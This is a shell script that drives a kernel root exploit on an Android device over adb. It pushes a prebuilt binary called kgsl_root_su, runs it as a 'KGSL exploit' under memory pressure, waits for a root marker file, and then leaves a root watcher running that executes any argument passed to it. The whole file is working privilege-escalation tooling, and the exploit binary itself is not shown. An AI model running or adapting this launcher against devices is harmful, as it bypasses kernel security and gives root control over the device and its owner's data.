#!/bin/sh
# Gain temporary kernel root and leave the root watcher running.
# With an argument, run that argument through the watcher instead.
set -e

ROOT=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd)
ADB=${ADB:-adb}

if [ $# -gt 0 ]; then
    exec "$ROOT/rroot.sh" "$@"
fi

$ADB wait-for-device
$ADB push "$ROOT/bin/kgsl_root_su" /data/local/tmp/ >/dev/null
$ADB shell 'chmod 755 /data/local/tmp/kgsl_root_su; rm -f /data/local/tmp/root_id /data/local/tmp/reroot.log'

echo "[*] running the KGSL exploit; this takes 4-5 minutes and may need a retry"
( $ADB shell 'cd /data/local/tmp && KGSL_ROUNDS=2 KGSL_PRESSURE_MB=3584 ./kgsl_root_su > reroot.log 2>&1' >/dev/null 2>&1 & )

i=0
while [ $i -lt 96 ]; do
    if $ADB shell 'test -s /data/local/tmp/root_id' 2>/dev/null; then
        break
    fi
    sleep 5
    i=$((i + 1))
done

if ! $ADB shell 'test -s /data/local/tmp/root_id' 2>/dev/null; then
    echo "[-] root was not acquired; run ./reroot.sh again" >&2
    $ADB shell 'tail -8 /data/local/tmp/reroot.log' 2>/dev/null || true
    exit 1
fi

echo "[+] root ready"
$ADB shell 'cat /data/local/tmp/root_id'
echo "run ./reroot.sh id to confirm"
